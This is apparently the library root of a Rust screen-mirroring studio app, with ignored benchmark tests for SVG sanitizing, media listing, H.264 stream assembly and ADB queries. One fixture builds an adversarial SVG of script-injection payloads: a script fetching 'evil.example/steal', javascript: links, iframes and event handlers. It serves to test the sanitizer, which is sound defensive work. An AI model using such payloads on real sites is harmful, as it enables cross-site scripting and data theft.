#![cfg_attr(not(test), deny(clippy::unwrap_used, clippy::expect_used))]

pub mod app_updater;
pub mod binary_finder;
pub mod color_grade;
pub mod command_builder;
pub mod error;
pub mod models;
pub mod obs_ws;
pub mod parsers;
pub mod photo_stream;
pub mod platform;
pub mod process_controller;
pub mod scrcpy_downloader;
pub mod storage;
pub mod studio_logic;
pub mod svg_sanitize;
#[cfg(feature = "tauri-app")]
pub mod tauri_app;
pub mod window_mirror;
pub mod wireless_adb;

#[cfg(test)]
mod perf_benchmarks {
    use super::*;
    use crate::models::StudioSettings;
    use crate::storage;
    use crate::studio_logic::compute_output_preview;
    use crate::svg_sanitize::sanitize_svg_bytes;
    use std::fs;
    use std::hint::black_box;
    use std::path::PathBuf;
    use std::time::{Instant, SystemTime, UNIX_EPOCH};

    fn make_clean_svg(target_bytes: usize) -> Vec<u8> {
        let mut s = String::with_capacity(target_bytes + 512);
        s.push_str(
            r##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1024 1024"><defs><linearGradient id="bg" x1="0" y1="0" x2="1" y2="1"><stop offset="0%" stop-color="#0ea5e9"/><stop offset="100%" stop-color="#6366f1"/></linearGradient><g id="dot"><circle cx="12" cy="12" r="8" fill="#ffffff"/></g></defs><rect width="1024" height="1024" rx="128" fill="url(#bg)"/>"##,
        );
        let mut idx = 0usize;
        while s.len() + 120 < target_bytes {
            let x = (idx * 37) % 900;
            let y = (idx * 53) % 900;
            s.push_str(&format!(
                r##"<path id="p{idx}" d="M{x} {y} C{} {} {} {} {} {} Z" fill="url(#bg)" stroke="#e2e8f0" stroke-width="2" opacity="0.85"/>"##,
                x + 20,
                y + 10,
                x + 40,
                y + 30,
                x + 60,
                y + 15
            ));
            if idx.is_multiple_of(10) {
                s.push_str(&format!(
                    r##"<use href="#dot" x="{x}" y="{y}"/><text x="{x}" y="{y}" font-size="14">Layer {idx}</text>"##
                ));
            }
            idx += 1;
        }
        s.push_str("</svg>");
        s.into_bytes()
    }

    fn make_adversarial_svg(target_bytes: usize) -> Vec<u8> {
        let mut s = String::with_capacity(target_bytes + 1024);
        s.push_str(
            r##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 512 512" onload="alert(1)"><script>fetch('https://evil.example/steal')</script><ScRiPt type="text/javascript">alert(2)</ScRiPt><foreignObject width="100" height="100"><div onclick="pwn()">hi</div></foreignObject><iframe src="https://evil.example/frame"></iframe><embed src="https://evil.example/a.swf"/><object data="https://evil.example/o"></object><image href="https://evil.example/a.png"/><image xlink:href="data:image/png;base64,AA=="/><use href="https://evil.example/s.svg#x"/><use href="#local"/><a href="javascript:alert(3)"><rect fill="url(https://evil.example/p)" width="10" height="10" onmouseover="x()"/></a><animate attributeName="href" to="javascript:alert(4)"/>"##,
        );
        let mut idx = 0usize;
        while s.len() + 140 < target_bytes {
            let x = (idx * 29) % 480;
            let y = (idx * 41) % 480;
            if idx.is_multiple_of(5) {
                s.push_str(&format!(
                    r##"<g onclick="evil({idx})"><rect x="{x}" y="{y}" width="32" height="32" style="fill:url(https://evil.example/{idx})"/></g>"##
                ));
            } else {
                s.push_str(&format!(
                    r##"<path d="M{x} {y} L{} {} L{} {} Z" fill="#38bdf8" opacity="0.7"/>"##,
                    x + 16,
                    y + 24,
                    x + 32,
                    y + 8
                ));
            }
            idx += 1;
        }
        s.push_str("</svg>");
        s.into_bytes()
    }

    fn unique_bench_dir(label: &str) -> PathBuf {
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0);
        std::env::temp_dir().join(format!(
            "scrcpy_studio_bench_{label}_{}_{nanos}",
            std::process::id()
        ))
    }

    fn make_sample_png_bytes(w: u32, h: u32) -> Vec<u8> {
        let mut buf = Vec::new();
        {
            let mut enc = png::Encoder::new(&mut buf, w, h);
            enc.set_color(png::ColorType::Rgba);
            enc.set_depth(png::BitDepth::Eight);
            let mut writer = enc.write_header().expect("png header");
            let pixels = vec![128u8; (w as usize) * (h as usize) * 4];
            writer.write_image_data(&pixels).expect("png data");
        }
        buf
    }

    #[test]
    #[ignore = "Release performance benchmark; run with cargo test --release --no-default-features bench_command_svg_storage -- --ignored --nocapture"]
    fn bench_command_svg_storage() {
        // 1. compute_output_preview (2,000 iterations)
        let settings = StudioSettings {
            record_filename_template: "{date}_{time}_{preset}_{codec}_{fps}".to_string(),
            preset_slug: "YouTube 4K Studio".to_string(),
            camera_size: "1920x1080".to_string(),
            camera_fps: 60,
            record_format: "mkv".to_string(),
            ..StudioSettings::default()
        };
        for _ in 0..10 {
            black_box(compute_output_preview(r"C:\Videos\Studio", &settings));
        }
        let preview_iters = 2_000usize;
        let t0 = Instant::now();
        for _ in 0..preview_iters {
            black_box(compute_output_preview(r"C:\Videos\Studio", &settings));
        }
        let preview_elapsed = t0.elapsed();

        // 2. sanitize_svg_bytes (clean ~8 KB, clean ~50 KB, adversarial ~8 KB)
        let clean_8k = make_clean_svg(8 * 1024);
        let clean_50k = make_clean_svg(50 * 1024);
        let adv_8k = make_adversarial_svg(8 * 1024);

        // Warm up OnceLock regexes
        let _ = black_box(sanitize_svg_bytes(&clean_8k).expect("clean 8k"));
        let _ = black_box(sanitize_svg_bytes(&adv_8k).expect("adv 8k"));

        let svg_8k_iters = 200usize;
        let t1 = Instant::now();
        for _ in 0..svg_8k_iters {
            black_box(sanitize_svg_bytes(&clean_8k).expect("clean 8k"));
        }
        let svg_clean_8k_elapsed = t1.elapsed();

        let svg_50k_iters = 100usize;
        let t2 = Instant::now();
        for _ in 0..svg_50k_iters {
            black_box(sanitize_svg_bytes(&clean_50k).expect("clean 50k"));
        }
        let svg_clean_50k_elapsed = t2.elapsed();

        let svg_adv_iters = 200usize;
        let t3 = Instant::now();
        for _ in 0..svg_adv_iters {
            black_box(sanitize_svg_bytes(&adv_8k).expect("adv 8k"));
        }
        let svg_adv_8k_elapsed = t3.elapsed();

        // 3. storage::list_photos (300 PNG files: cold scan + warm repeated scan)
        let photo_dir = unique_bench_dir("photos_300");
        fs::create_dir_all(&photo_dir).expect("create photo_dir");
        let png_bytes = make_sample_png_bytes(64, 36);
        for i in 0..300usize {
            let path = photo_dir.join(format!("Photo_20261230_{i:04}.png"));
            fs::write(&path, &png_bytes).expect("write png");
        }
        for i in 0..20usize {
            fs::write(photo_dir.join(format!("notes_{i:02}.txt")), b"ignore").expect("write txt");
        }

        let t_photo_cold = Instant::now();
        let cold_photos = black_box(storage::list_photos(&photo_dir));
        let photo_cold_elapsed = t_photo_cold.elapsed();
        assert_eq!(cold_photos.len(), 300);
        assert_eq!(cold_photos[0].width, 64);
        assert_eq!(cold_photos[0].height, 36);

        let photo_warm_iters = 50usize;
        let t_photo_warm = Instant::now();
        for _ in 0..photo_warm_iters {
            let res = black_box(storage::list_photos(&photo_dir));
            assert_eq!(res.len(), 300);
        }
        let photo_warm_elapsed = t_photo_warm.elapsed();
        let _ = fs::remove_dir_all(&photo_dir);

        // 4. storage::list_recordings (300 recording files: .mkv / .mp4)
        let rec_dir = unique_bench_dir("recs_300");
        fs::create_dir_all(&rec_dir).expect("create rec_dir");
        for i in 0..300usize {
            let ext = if i % 2 == 0 { "mkv" } else { "mp4" };
            let path = rec_dir.join(format!("YT_2026-12-30_{i:04}.{ext}"));
            fs::write(&path, b"dummy-recording-header-bytes").expect("write rec");
        }
        for i in 0..20usize {
            fs::write(rec_dir.join(format!("sidecar_{i:02}.json")), b"{}").expect("write json");
        }
        let rec_dir_str = rec_dir.to_string_lossy().into_owned();
        let rec_iters = 50usize;
        let t_rec = Instant::now();
        for _ in 0..rec_iters {
            let res = black_box(storage::list_recordings(&rec_dir_str));
            assert_eq!(res.len(), 300);
        }
        let rec_elapsed = t_rec.elapsed();
        let _ = fs::remove_dir_all(&rec_dir);

        println!("=== BENCHMARK RESULTS ===");
        println!(
            "compute_output_preview ({preview_iters} iters): total={:.3} ms, per_call={:.3} us",
            preview_elapsed.as_secs_f64() * 1e3,
            preview_elapsed.as_secs_f64() * 1e6 / (preview_iters as f64)
        );
        println!(
            "sanitize_svg_bytes clean ~8KB ({} B, {svg_8k_iters} iters): total={:.3} ms, per_call={:.3} us",
            clean_8k.len(),
            svg_clean_8k_elapsed.as_secs_f64() * 1e3,
            svg_clean_8k_elapsed.as_secs_f64() * 1e6 / (svg_8k_iters as f64)
        );
        println!(
            "sanitize_svg_bytes clean ~50KB ({} B, {svg_50k_iters} iters): total={:.3} ms, per_call={:.3} us",
            clean_50k.len(),
            svg_clean_50k_elapsed.as_secs_f64() * 1e3,
            svg_clean_50k_elapsed.as_secs_f64() * 1e6 / (svg_50k_iters as f64)
        );
        println!(
            "sanitize_svg_bytes adversarial ~8KB ({} B, {svg_adv_iters} iters): total={:.3} ms, per_call={:.3} us",
            adv_8k.len(),
            svg_adv_8k_elapsed.as_secs_f64() * 1e3,
            svg_adv_8k_elapsed.as_secs_f64() * 1e6 / (svg_adv_iters as f64)
        );
        println!(
            "storage::list_photos 300 PNGs (cold, 1 iter): total={:.3} ms",
            photo_cold_elapsed.as_secs_f64() * 1e3
        );
        println!(
            "storage::list_photos 300 PNGs (warm, {photo_warm_iters} iters): total={:.3} ms, per_call={:.3} ms",
            photo_warm_elapsed.as_secs_f64() * 1e3,
            photo_warm_elapsed.as_secs_f64() * 1e3 / (photo_warm_iters as f64)
        );
        println!(
            "storage::list_recordings 300 files ({rec_iters} iters): total={:.3} ms, per_call={:.3} ms",
            rec_elapsed.as_secs_f64() * 1e3,
            rec_elapsed.as_secs_f64() * 1e3 / (rec_iters as f64)
        );
    }

    fn build_h264_annexb_stream(target_bytes: usize) -> Vec<u8> {
        let sps = [0x67u8, 0x64, 0x00, 0x2A, 0xAC, 0xD9, 0x40, 0x78, 0x02, 0x27];
        let pps = [0x68u8, 0xEE, 0x0D, 0x8B];
        let mut stream = Vec::with_capacity(target_bytes + 512 * 1024);
        let mut frame = 0usize;
        while stream.len() < target_bytes {
            let is_idr = frame.is_multiple_of(30);
            if is_idr {
                stream.extend_from_slice(&[0, 0, 0, 1]);
                stream.extend_from_slice(&sps);
                stream.extend_from_slice(&[0, 0, 0, 1]);
                stream.extend_from_slice(&pps);
                stream.extend_from_slice(&[0, 0, 0, 1, 0x65, 0x88]);
                let payload_len = 256 * 1024;
                stream.extend((0..payload_len).map(|i| (((i * 37 + frame * 13) % 251) + 1) as u8));
            } else {
                stream.extend_from_slice(&[0, 0, 0, 1, 0x41, 0x9A]);
                let payload_len = 64 * 1024;
                stream.extend((0..payload_len).map(|i| (((i * 29 + frame * 7) % 251) + 1) as u8));
            }
            frame += 1;
        }
        // Trailing start code to flush the final AU during push
        stream.extend_from_slice(&[0, 0, 0, 1, 0x09, 0x10]);
        stream
    }

    fn old_wgc_scale_and_encode(
        src_bgra: &[u8],
        src_stride: usize,
        src_w: u32,
        src_h: u32,
        max_width: u32,
        last_rgba: &mut Vec<u8>,
    ) -> Option<Vec<u8>> {
        let cap_max = max_width.max(160);
        let (dst_w, dst_h) = if src_w > cap_max {
            let dw = cap_max;
            let dh = (((u64::from(src_h) * u64::from(dw)) / u64::from(src_w)) as u32).max(2);
            (dw, dh)
        } else {
            (src_w, src_h)
        };
        let need = (dst_w as usize)
            .saturating_mul(dst_h as usize)
            .saturating_mul(4);
        last_rgba.resize(need, 0);
        for dy in 0..(dst_h as usize) {
            let sy = (dy * (src_h as usize)) / (dst_h as usize);
            let row_slice = &src_bgra[sy * src_stride..sy * src_stride + (src_w as usize) * 4];
            let dst_row = dy * (dst_w as usize) * 4;
            for dx in 0..(dst_w as usize) {
                let sx = (dx * (src_w as usize)) / (dst_w as usize);
                let si = sx * 4;
                let di = dst_row + dx * 4;
                last_rgba[di] = row_slice[si + 2];
                last_rgba[di + 1] = row_slice[si + 1];
                last_rgba[di + 2] = row_slice[si];
                last_rgba[di + 3] = 255;
            }
        }
        let cloned = last_rgba.clone();
        window_mirror::encode_rgba_mirror_packet(dst_w, dst_h, &cloned)
    }

    #[test]
    #[ignore]
    fn bench_capture_stream_and_adb() {
        // 1. AnnexBAssembler::push (~16 MB realistic 1080p stream in 1-4 KB TCP chunks)
        let stream = build_h264_annexb_stream(16 * 1024 * 1024);
        let chunk_sizes = [1024usize, 1460, 2048, 3072, 4096, 1280, 2560];
        let t0 = Instant::now();
        let mut asm = photo_stream::AnnexBAssembler::new();
        let mut offset = 0usize;
        let mut ci = 0usize;
        let mut total_pkts = 0usize;
        let mut total_bytes = 0usize;
        while offset < stream.len() {
            let csz = chunk_sizes[ci % chunk_sizes.len()].min(stream.len() - offset);
            ci += 1;
            let pkts = asm.push(&stream[offset..offset + csz]);
            for p in pkts {
                total_pkts += 1;
                total_bytes += p.len();
            }
            offset += csz;
        }
        for p in asm.flush() {
            total_pkts += 1;
            total_bytes += p.len();
        }
        let annexb_ms = t0.elapsed().as_secs_f64() * 1000.0;
        println!(
            "[BENCH] 1_annex_b_16mb_chunks: {annexb_ms:.3} ms (input={:.2} MB, pkts={total_pkts}, out={:.2} MB)",
            stream.len() as f64 / (1024.0 * 1024.0),
            total_bytes as f64 / (1024.0 * 1024.0)
        );

        // 2. FramedPacketDecoder::push_packet (1,000 framed IDR + P-frames)
        let config_payload = [
            0u8, 0, 0, 1, 0x67, 0x64, 0x00, 0x2A, 0xAC, 0xD9, 0x40, 0x78, 0x02, 0x27, 0, 0, 0, 1,
            0x68, 0xEE, 0x0D, 0x8B,
        ];
        let idr_payload: Vec<u8> = [0u8, 0, 0, 1, 0x65, 0x88]
            .into_iter()
            .chain((0..(128 * 1024)).map(|i| (((i * 31) % 251) + 1) as u8))
            .collect();
        let p_payload: Vec<u8> = [0u8, 0, 0, 1, 0x41, 0x9A]
            .into_iter()
            .chain((0..(16 * 1024)).map(|i| (((i * 17) % 251) + 1) as u8))
            .collect();
        let t1 = Instant::now();
        let mut dec = photo_stream::FramedPacketDecoder::new();
        assert!(dec
            .push_packet(
                photo_stream::FramedPacketDecoder::FLAG_CONFIG,
                &config_payload
            )
            .is_none());
        let mut framed_out_bytes = 0usize;
        for i in 0u64..1000 {
            let is_idr = i % 30 == 0;
            let flags = if is_idr {
                photo_stream::FramedPacketDecoder::FLAG_KEY_FRAME | (i * 16_666)
            } else {
                i * 16_666
            };
            let payload = if is_idr { &idr_payload } else { &p_payload };
            let pkt = dec.push_packet(flags, payload).expect("decoded packet");
            framed_out_bytes += pkt.len();
            black_box(pkt);
        }
        let framed_ms = t1.elapsed().as_secs_f64() * 1000.0;
        println!(
            "[BENCH] 2_framed_decoder_1000: {framed_ms:.3} ms (out={:.2} MB)",
            framed_out_bytes as f64 / (1024.0 * 1024.0)
        );

        // 3. Window mirror frame scaling + BGRA->RGBA + packet encoding (60 frames each)
        let src_land_w = 1920u32;
        let src_land_h = 1080u32;
        let src_land: Vec<u8> = (0..(src_land_w * src_land_h * 4))
            .map(|i| (i.wrapping_mul(29)) as u8)
            .collect();
        let mut last_rgba = Vec::new();
        let mut land_bytes = 0usize;
        let t2 = Instant::now();
        for _ in 0..60 {
            let pkt = old_wgc_scale_and_encode(
                &src_land,
                (src_land_w * 4) as usize,
                src_land_w,
                src_land_h,
                768,
                &mut last_rgba,
            )
            .expect("land pkt");
            land_bytes += pkt.len();
            black_box(pkt);
        }
        let land_old_ms = t2.elapsed().as_secs_f64() * 1000.0;
        println!(
            "[BENCH] 3a_mirror_land_old_60f: {land_old_ms:.3} ms (bytes/frame={})",
            land_bytes / 60
        );

        let src_port_w = 1080u32;
        let src_port_h = 1920u32;
        let src_port: Vec<u8> = (0..(src_port_w * src_port_h * 4))
            .map(|i| (i.wrapping_mul(31)) as u8)
            .collect();
        last_rgba.clear();
        let mut port_bytes = 0usize;
        let t3 = Instant::now();
        for _ in 0..60 {
            let pkt = old_wgc_scale_and_encode(
                &src_port,
                (src_port_w * 4) as usize,
                src_port_w,
                src_port_h,
                768,
                &mut last_rgba,
            )
            .expect("port pkt");
            port_bytes += pkt.len();
            black_box(pkt);
        }
        let port_old_ms = t3.elapsed().as_secs_f64() * 1000.0;
        println!(
            "[BENCH] 3b_mirror_port_old_60f: {port_old_ms:.3} ms (bytes/frame={})",
            port_bytes / 60
        );

        let mut x_lut = Vec::new();
        let mut out_pkt = Vec::new();
        let mut land_new_bytes = 0usize;
        let t2n = Instant::now();
        for _ in 0..60 {
            let (w, h) = window_mirror::scale_bgra_to_rgba_packet(
                &src_land,
                (src_land_w * 4) as usize,
                src_land_w,
                src_land_h,
                768,
                &mut x_lut,
                &mut out_pkt,
            )
            .expect("land new pkt");
            black_box((w, h, out_pkt.as_slice()));
            land_new_bytes += out_pkt.len();
        }
        let land_new_ms = t2n.elapsed().as_secs_f64() * 1000.0;
        println!(
            "[BENCH] 3c_mirror_land_new_60f: {land_new_ms:.3} ms (bytes/frame={})",
            land_new_bytes / 60
        );

        x_lut.clear();
        let mut port_new_bytes = 0usize;
        let t3n = Instant::now();
        for _ in 0..60 {
            let (w, h) = window_mirror::scale_bgra_to_rgba_packet(
                &src_port,
                (src_port_w * 4) as usize,
                src_port_w,
                src_port_h,
                768,
                &mut x_lut,
                &mut out_pkt,
            )
            .expect("port new pkt");
            black_box((w, h, out_pkt.as_slice()));
            port_new_bytes += out_pkt.len();
        }
        let port_new_ms = t3n.elapsed().as_secs_f64() * 1000.0;
        println!(
            "[BENCH] 3d_mirror_port_new_60f: {port_new_ms:.3} ms (bytes/frame={})",
            port_new_bytes / 60
        );

        // 4. Subprocess spawn (50 iterations) vs ADB smart-socket TCP (50 iterations)
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .expect("tokio runtime");
        rt.block_on(async {
            let t4 = Instant::now();
            let mut sub_bytes = 0usize;
            for _ in 0..50 {
                let out = process_controller::run_tool_async(
                    "/bin/sh",
                    &[
                        "-c",
                        "printf 'List of devices attached\\nABCDEF012345\\tdevice product:oriole model:Pixel_6 device:oriole transport_id:1\\n\\n'",
                    ],
                    5000,
                )
                .await;
                sub_bytes += out.stdout.len();
            }
            let sub_ms = t4.elapsed().as_secs_f64() * 1000.0;
            println!(
                "[BENCH] 4a_adb_subprocess_50x: {sub_ms:.3} ms (total_bytes={sub_bytes})"
            );

            use tokio::io::{AsyncReadExt, AsyncWriteExt};
            let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
                .await
                .expect("bind bench mock adb");
            let addr = listener.local_addr().expect("mock adb addr");
            let server = tokio::spawn(async move {
                let body = b"ABCDEF012345\tdevice product:oriole model:Pixel_6 device:oriole transport_id:1\n";
                let resp = format!("OKAY{:04x}{}", body.len(), String::from_utf8_lossy(body));
                for _ in 0..50 {
                    let (mut sock, _) = listener.accept().await.expect("accept");
                    let _ = sock.set_nodelay(true);
                    let mut req = [0u8; 18];
                    let _ = sock.read_exact(&mut req).await;
                    let _ = sock.write_all(resp.as_bytes()).await;
                }
            });

            let t4b = Instant::now();
            let mut tcp_devs = 0usize;
            for _ in 0..50 {
                let devs = process_controller::adb_smart_query_devices_at(addr)
                    .await
                    .expect("tcp query");
                tcp_devs += devs.len();
            }
            let tcp_ms = t4b.elapsed().as_secs_f64() * 1000.0;
            server.await.expect("mock adb server done");
            println!(
                "[BENCH] 4b_adb_smart_tcp_50x: {tcp_ms:.3} ms (devs={tcp_devs}, vs_sub={:.2}x)",
                sub_ms / tcp_ms
            );
        });
    }
}
